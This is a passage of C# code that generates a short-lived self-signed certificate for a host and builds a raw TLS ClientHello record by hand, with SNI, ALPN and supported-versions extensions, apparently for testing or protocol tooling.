        var request = new CertificateRequest($"CN={host}", key, HashAlgorithmName.SHA256, RSASignaturePadding.Pkcs1);
        request.CertificateExtensions.Add(new X509BasicConstraintsExtension(false, false, 0, false));
        var san = new SubjectAlternativeNameBuilder();
        san.AddDnsName(host);
        request.CertificateExtensions.Add(san.Build());
        using var created = request.CreateSelfSigned(DateTimeOffset.UtcNow.AddDays(-1), DateTimeOffset.UtcNow.AddDays(30));
        var pfx = created.Export(X509ContentType.Pkcs12);
        return new X509Certificate2(pfx, (string?)null, X509KeyStorageFlags.Exportable);
    }

    private static byte[] BuildClientHello(string host, ushort[] ciphers)
    {
        var random = new byte[32];
        RandomNumberGenerator.Fill(random);
        using var body = new MemoryStream();
        void WriteUInt16(Stream s, ushort value)
        {
            s.WriteByte((byte)(value >> 8));
            s.WriteByte((byte)value);
        }

        WriteUInt16(body, 0x0303);
        body.Write(random);
        body.WriteByte(0); // session id length
        WriteUInt16(body, (ushort)(ciphers.Length * 2));
        foreach (var cipher in ciphers) WriteUInt16(body, cipher);
        body.WriteByte(1);
        body.WriteByte(0); // compression: null

        using var extensions = new MemoryStream();
        void AddExtension(ushort type, byte[] data)
        {
            WriteUInt16(extensions, type);
            WriteUInt16(extensions, (ushort)data.Length);
            extensions.Write(data);
        }

        var hostBytes = Encoding.ASCII.GetBytes(host);
        using (var sni = new MemoryStream())
        {
            WriteUInt16(sni, (ushort)(hostBytes.Length + 3));
            sni.WriteByte(0);
            WriteUInt16(sni, (ushort)hostBytes.Length);
            sni.Write(hostBytes);
            AddExtension(0x0000, sni.ToArray());
        }
        using (var groups = new MemoryStream())
        {
            WriteUInt16(groups, 4);
            WriteUInt16(groups, 0x001d);
            WriteUInt16(groups, 0x0017);
            AddExtension(0x000a, groups.ToArray());
        }
        AddExtension(0x000b, new byte[] { 1, 0 });
        using (var alpn = new MemoryStream())
        {
            WriteUInt16(alpn, 3);
            alpn.WriteByte(2);
            alpn.WriteByte((byte)'h');
            alpn.WriteByte((byte)'2');
            AddExtension(0x0010, alpn.ToArray());
        }
        using (var versions = new MemoryStream())
        {
            versions.WriteByte(4);
            WriteUInt16(versions, 0x0304);
            WriteUInt16(versions, 0x0303);
            AddExtension(0x002b, versions.ToArray());
        }
        WriteUInt16(body, (ushort)extensions.Length);
        extensions.Position = 0;
        extensions.CopyTo(body);

        var bodyBytes = body.ToArray();
        var handshake = new byte[4 + bodyBytes.Length];
        handshake[0] = 1;
        handshake[1] = (byte)(bodyBytes.Length >> 16);
        handshake[2] = (byte)(bodyBytes.Length >> 8);
        handshake[3] = (byte)bodyBytes.Length;
        bodyBytes.CopyTo(handshake, 4);

        var record = new byte[5 + handshake.Length];
        record[0] = 22;
        record[1] = 3;
        record[2] = 1;
        BinaryPrimitives.WriteUInt16BigEndian(record.AsSpan(3, 2), (ushort)handshake.Length);
        handshake.CopyTo(record, 5);
        return record;
    }
}
